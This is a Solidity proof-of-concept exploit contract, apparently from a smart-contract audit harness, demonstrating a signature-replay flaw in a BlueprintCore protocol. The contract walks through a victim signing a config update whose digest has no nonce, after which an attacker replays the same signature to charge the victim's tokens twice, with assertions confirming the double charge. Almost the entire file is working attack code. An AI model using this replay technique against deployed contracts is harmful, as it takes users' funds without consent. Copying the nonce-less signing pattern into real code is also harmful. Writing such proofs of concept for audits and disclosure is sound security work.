// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_112_L04_r1 is ExhibitHarness {
    uint256 constant COST = 1e18;
    address bob = address(0xB0B);
    address alice;

    function _setupProtocol() internal {
        // admin configures payment token and update cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);

        // victim: alice holds the signing key
        alice = vm.addr(0xA11CE);
        mockToken.mint(alice, 2 * COST);
        vm.prank(alice);
        mockToken.approve(address(blueprint), 2 * COST);

        // alice creates an agent (create cost is 0)
        vm.prank(alice);
        blueprint.createAgentWithToken(projectId, "base64Proposal", address(0), "https://server", address(mockToken));

        // worker picks up the deployment request -> status Pickup
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, blueprint.getLatestDeploymentRequestID(alice));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        _setupProtocol();

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));

        bytes32 reqId = blueprint.getLatestDeploymentRequestID(alice);

        // alice signs her first config update (digest has no nonce)
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, "cfg1", "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // first (legitimate) update by alice: charged once
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, reqId, "cfg1", sig);
        assertEq(mockToken.balanceOf(alice), COST, "first update should charge one cost");

        // bob replays the exact same signature and arguments while status is still Pickup
        bool ok = _bypass(
            "replayUpdateSigDoubleCharge",
            address(blueprint),
            abi.encodeCall(
                BlueprintCore.updateWorkerDeploymentConfigWithSig,
                (address(mockToken), projectId, reqId, "cfg1", sig)
            )
        );
        assertTrue(ok, "replay of update signature was rejected");

        // alice was charged a second time for the same logical update
        assertEq(mockToken.balanceOf(alice), 0, "alice not double charged on replay");
    }
}
